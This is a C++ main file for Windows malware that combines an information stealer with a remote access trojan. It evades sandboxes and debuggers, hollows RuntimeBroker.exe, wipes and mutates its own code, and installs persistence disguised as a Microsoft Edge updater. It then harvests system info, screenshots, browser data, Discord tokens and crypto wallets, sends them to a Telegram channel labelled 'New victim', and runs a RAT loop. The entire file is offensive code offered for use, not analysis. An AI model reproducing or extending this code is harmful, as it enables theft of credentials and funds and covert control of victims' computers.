// main.cpp
#include <windows.h>
#include <fstream>
#include <filesystem>
#include <thread>

#include "util/xstr.hpp"
#include "util/antidebug.hpp"
#include "util/sandbox.hpp"
#include "util/hollow.hpp"
#include "util/pe_wipe.hpp"
#include "util/selfmod.hpp"
#include "util/persist.hpp"
#include "util/telegram.hpp"
#include "stealer/browser.hpp"
#include "stealer/discord_token.hpp"
#include "stealer/crypto_wallet.hpp"
#include "stealer/system_info.hpp"
#include "stealer/screenshot.hpp"
#include "rat/rat.hpp"

namespace fs = std::filesystem;

static const char* HOLLOW_TARGET = XS("C:\\Windows\\System32\\RuntimeBroker.exe");

static void send_wallets(const std::vector<stealer::WalletFile>& wallets) {
    if (wallets.empty()) return;
    std::error_code ec;
    for (auto& w : wallets) {
        if (!fs::exists(w.file_path, ec)) continue;
        tg::send_file(w.file_path, XS("💰 ") + w.wallet_name);
    }
}

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {

    // ── Layer 1 : Anti-sandbox ───────────────────────────────────────────────
    if (is_sandbox()) {
        Sleep(12 * 60 * 1000);
        return 0;
    }

    // ── Layer 2 : Anti-debug (thread séparé) ────────────────────────────────
    std::thread([] { antidebug_loop(); }).detach();

    // ── Layer 3 : Process hollowing ──────────────────────────────────────────
    {
        HANDLE mtx = CreateMutexA(nullptr, TRUE,
                                  XS("Global\\MsEdgeUpd_7f3a"));
        if (GetLastError() == ERROR_ALREADY_EXISTS) {
            CloseHandle(mtx);
            goto stealer_start;
        }
        auto payload = hollow::load_self();
        if (hollow::hollow_into(HOLLOW_TARGET, payload)) {
            CloseHandle(mtx);
            return 0;
        }
        CloseHandle(mtx);
    }

stealer_start:

    // ── Layer 4 : PE header wipe ─────────────────────────────────────────────
    wipe_pe_header();

    // ── Layer 5 : .text mutation ─────────────────────────────────────────────
    mutate_text_section();

    // ── Layer 6 : Persistence ────────────────────────────────────────────────
    {
        const char* pname = XS("MicrosoftEdgeUpdate");
        if (!persist::is_installed(pname))
            persist::install_to_appdata(pname);
        else if (!persist::hash_matches(pname))
            persist::update(pname);
    }

    // ── Stealer ──────────────────────────────────────────────────────────────

    // System info
    {
        auto sys = stealer::collect_system_info();
        tg::send_message(XS("🆕 <b>New victim</b>\n")
                         + stealer::format_system_info(sys));
    }

    // Screenshot
    {
        std::string scr = stealer::take_screenshot();
        if (!scr.empty()) {
            tg::send_photo(scr, XS("🖥️ Screenshot"));
            fs::remove(scr);
        }
    }

    // Browsers
    {
        auto browsers = stealer::steal_all_browsers();
        std::string dump = stealer::export_browser_data(browsers);
        if (!dump.empty()) {
            fs::path tmp = fs::temp_directory_path() / XS("br.txt");
            { std::ofstream f(tmp); f << dump; }
            tg::send_file(tmp.string(), XS("🌐 Browsers"));
            fs::remove(tmp);
        }
    }

    // Discord
    {
        auto tokens = stealer::steal_discord_tokens();
        if (!tokens.empty()) {
            std::string dump = stealer::format_discord_tokens(tokens);
            fs::path tmp = fs::temp_directory_path() / XS("dc.txt");
            { std::ofstream f(tmp); f << dump; }
            tg::send_file(tmp.string(), XS("💬 Discord"));
            fs::remove(tmp);
        }
    }

    // Crypto wallets
    {
        auto wallets = stealer::steal_crypto_wallets();
        send_wallets(wallets);
    }

    // ── RAT loop ─────────────────────────────────────────────────────────────
    rat::run_loop();
    return 0;
}